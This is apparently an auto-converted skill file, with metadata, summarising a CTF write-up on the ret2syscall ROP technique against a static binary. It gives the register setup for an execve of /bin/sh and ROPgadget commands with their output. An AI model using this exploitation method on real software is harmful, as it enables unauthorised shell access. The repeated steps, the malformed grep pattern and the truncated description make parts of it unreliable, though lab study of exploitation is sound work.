---
id: challenge-ret2syscall-0fe93e
name: Ret2syscall
description: This is similar to Ret2lib, however, in this case we won't be calling a function from a library. In this case, everything will be prepared to call the syscall sys_execve with some arguments to execute /bin/sh. This technique is usually performed on binaries that are compiled statically, so there might be plenty of gadgets and syscall instructions. In order to prepare the call for the syscall it's needed the following configuration: rax: 59 Specify sys_execve rdi: ptr to "/bin/sh" specify file to execute rsi: 0 specify no arguments passed rdx: 0 specify no environment variables passed So, basic
category: pwn
triggers: [ret2syscall, rop, unknown]
tools: [python, pwntools, gdb, file, git]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-58b5861d5c76
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2syscall

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-58b5861d5c76.json` (`TECH-89407FB1B597D355`)
**Source validation:** `imported`

## When to use

- Ret2syscall
- rop
- Unknown

## Steps

### 1. Register gadgets

Let's start by finding how to control those registers: With these addresses it's possible to write the content in the stack and load it into the registers.

```bash
ROPgadget --binary speedrun-001 | grep -E "pop (rdi|rsi|rdx\rax) ; ret"
0x0000000000415664 : pop rax ; ret
0x0000000000400686 : pop rdi ; ret
0x00000000004101f3 : pop rsi ; ret
0x00000000004498b5 : pop rdx ; ret
```

### 2. Writable memory

First you need to find a writable place in the memory

**Expected:** gef> vmmap [ Legend: Code | Heap | Stack ] Start End Offset Perm Path 0x0000000000400000 0x00000000004b6000 0x0000000000000000 r-x /home/kali/git/nightmare/modules/07-bof_static/dcquals19_speedrun1/speedrun-001 0x00000000006b6000 0x00000000006bc000 0x00000000000b6000 rw- /home/kali/git/nightmare/modules/07-bof_static/dcquals19_speedrun1/speedrun-001 0x00000000006bc000 0x00000000006e0000 0x0000000000000000 rw- [heap]

### 3. Write String in memory

Then you need to find a way to write arbitrary content in this address

```python
ROPgadget --binary speedrun-001 | grep " : mov qword ptr \["
mov qword ptr [rax], rdx ; ret #Write in the rax address the content of rdx
```

### 4. Automate ROP chain

The following command creates a full sys_execve ROP chain given a static binary when there are write-what-where gadgets and syscall instructions:

```bash
ROPgadget --binary vuln --ropchain
```

### 5. Register gadgets

Let's start by finding how to control those registers: With these addresses it's possible to write the content in the stack and load it into the registers.

```bash
ROPgadget --binary speedrun-001 | grep -E "pop (rdi|rsi|rdx\rax) ; ret"
0x0000000000415664 : pop rax ; ret
0x0000000000400686 : pop rdi ; ret
0x00000000004101f3 : pop rsi ; ret
0x00000000004498b5 : pop rdx ; ret
```

### 6. Write String in memory

Then you need to find a way to write arbitrary content in this address

```bash
ROPgadget --binary speedrun-001 | grep " : mov qword ptr \["
mov qword ptr [rax], rdx ; ret #Write in the rax address the content of rdx
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
